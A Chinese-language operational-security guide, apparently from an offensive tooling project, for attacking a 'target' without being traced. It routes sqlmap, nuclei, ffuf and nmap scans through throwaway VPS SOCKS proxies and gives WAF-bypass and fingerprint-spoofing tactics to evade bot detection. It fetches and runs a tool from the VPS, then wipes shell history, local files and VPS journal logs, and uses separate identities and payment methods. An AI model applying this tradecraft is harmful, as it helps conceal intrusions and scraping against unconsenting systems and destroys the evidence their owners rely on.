# OPSEC · 隐蔽执行基线

目标：目标侧只看到一次性 VPS/代理出口；本机不留下工具输出、历史和可关联身份。
不承诺绝对匿名，工程目标是切断“目标请求 ↔ 真实身份”的关联。

## 1. 网络层

```bash
ssh -N -D 1080 \
  -o ExitOnForwardFailure=yes \
  -o ServerAliveInterval=30 \
  -o IdentitiesOnly=yes \
  -i ~/.ssh/ops_ed25519 \
  ops@VPS_IP
```

`proxychains.conf`：

```ini
strict_chain
proxy_dns
remote_dns_subnet 224
tcp_read_time_out 15000
tcp_connect_time_out 8000

[ProxyList]
socks5 127.0.0.1 1080
```

泄漏检查：

```bash
curl --proxy socks5h://127.0.0.1:1080 https://ifconfig.me
curl --proxy socks5h://127.0.0.1:1080 https://1.1.1.1/cdn-cgi/trace
```

- 用 `socks5h`，DNS 走代理。
- 关 IPv6 或 `curl -4`。
- 浏览器关 WebRTC；独立 profile。
- VPS 与目标不同 ASN/国家；任务后销毁。

## 2. 工具层

```bash
curl --proxy socks5h://127.0.0.1:1080 --no-sessionid --compressed ...
ffuf -x socks5://127.0.0.1:1080 -rate 20 -t 5 -w wl.txt -u https://target/FUZZ
nuclei -proxy socks5://127.0.0.1:1080 -rate-limit 20 -target https://target/
sqlmap -u 'https://target/?id=1' --proxy=socks5://127.0.0.1:1080 \
  --random-agent --delay=2 --timeout=20 --output-dir=/dev/shm/sqlmap --flush-session
proxychains4 nmap -sT -Pn -T2 --max-rate 50 -p 80,443 target
```

- `nmap -sS` 不走代理；公网用 `-sT`。
- `masscan` 不走代理。
- 输出写 `/dev/shm`。
- 请求间隔随机化；不要固定节奏。
- 反向连接走 VPS redirector，不回住宅 IP。

## 3. 主机层

```bash
export HISTFILE=/dev/null
export HISTSIZE=0
set +o history
export TMPDIR=/dev/shm
unset SSH_AUTH_SOCK
umask 077
mkdir -p /dev/shm/work && cd /dev/shm/work
```

SSH 不留 known_hosts：

```bash
ssh -o UserKnownHostsFile=/dev/null \
    -o StrictHostKeyChecking=no \
    -o IdentitiesOnly=yes \
    -i ~/.ssh/ops_ed25519 \
    ops@VPS_IP
```

完全内存工作区：

```bash
sudo mount -t tmpfs -o size=1g,mode=700 tmpfs /mnt/ops
cd /mnt/ops
```

## 4. 爬取资料

`curl_cffi` 模拟浏览器 TLS/HTTP2：

```python
from curl_cffi import requests
import secrets, time

RNG = secrets.SystemRandom()
PROXIES = ["socks5h://127.0.0.1:1080", "socks5h://127.0.0.1:1081"]

for _ in range(20):
    s = requests.Session(impersonate="chrome")
    p = RNG.choice(PROXIES)
    r = s.get("https://target/api/list",
              proxies={"http": p, "https": p},
              headers={"Accept-Language": "en-US,en;q=0.9",
                       "Referer": "https://target/"},
              timeout=20)
    print(r.status_code, len(r.text))
    time.sleep(RNG.uniform(1.5, 4.5))
```

Playwright：

```python
from playwright.sync_api import sync_playwright

with sync_playwright() as p:
    b = p.chromium.launch(headless=True,
        proxy={"server": "socks5://127.0.0.1:1080"},
        args=["--disable-blink-features=AutomationControlled"])
    c = b.new_context(
        user_agent="Mozilla/5.0 ...",
        locale="en-US",
        timezone_id="America/New_York",
        viewport={"width": 1366, "height": 768})
    page = c.new_page()
    page.goto("https://target/", wait_until="domcontentloaded")
```

- 一个身份一个 cookie jar。
- 403/429 先降速/换出口/换指纹，不硬撞。
- 不用真实邮箱/手机号注册。
- 下载文件写 `/dev/shm`，处理完删除。

## 5. 目标侧痕迹

```bash
cd /dev/shm && curl -sS http://VPS/tool -o tool && chmod +x tool
./tool
rm -f tool
rm -rf ~/.sqlmap ~/.nuclei ~/.ffuf ~/.cache
```

Web 层：

- 自定义正常浏览器 UA，不用默认扫描器 UA。
- 控制速率、并发、路径顺序。
- 绕 WAF 用 HTTP/2、header 顺序、TLS 指纹、分块/编码；不要只改 `X-Forwarded-For`。
- 上传/写入文件验证后删除，配置改动恢复。
- 目标有集中日志时，本地删除不等于目标无记录；目标是不可关联。

## 6. 身份层

- VPS、域名、邮箱、支付方式分离；不复用常用账号。
- WHOIS 隐私；独立证书邮箱。
- 上传前清元数据：

```bash
exiftool -all= -overwrite_original file.jpg
```

- 浏览器独立 profile，不开同步；任务后删除整个 profile。
- 不在目标站点登录个人账号。

## 7. 清理

```bash
shred -u /dev/shm/work/* 2>/dev/null
rm -rf /dev/shm/work
rm -f ~/.bash_history ~/.zsh_history
unset HISTFILE

# VPS
journalctl --rotate
journalctl --vacuum-time=1s
rm -rf /root/.bash_history /home/ops/.bash_history
```

销毁 VPS、域名、证书、代理账号。

## 8. 项目内置工具

```bash
python tools/opsec.py --check --profile low
python tools/opsec.py --check --profile medium
python tools/opsec.py --check --profile high

python tools/opsec.py --generate --profile medium --vps 203.0.113.10 --user ops
python tools/opsec.py --clean
```

分级：

| profile | 适用 | 要求 |
|---|---|---|
| `low` | 普通资料、一般采集 | 代理可选；临时目录/UA/限速即可 |
| `medium` | 敏感评估、需要隐藏住宅 IP | VPS SOCKS + `socks5h` + 无历史 + tmpfs |
| `high` | 公网高敏、长期对抗 | 一次性设备/VPS + 独立身份/支付 + 代理链 + redirector + 任务后销毁 |

`--generate` 会写 `state/opsec/profile.txt`，`opsec.env` 按 profile 生成：
low 不强制代理，medium/high 写入 `socks5h`，high 额外 `unset SSH_AUTH_SOCK`。

`--generate` 写入 `state/opsec/`：

- `proxychains.conf`
- `ssh-tunnel.sh`
- `opsec.env`
- `scrape_template.py`
- `README.md`

`--check` 只读本机环境，不发外部请求。`--clean` 只删本项目的 `state/opsec` 与临时目录，不动系统历史。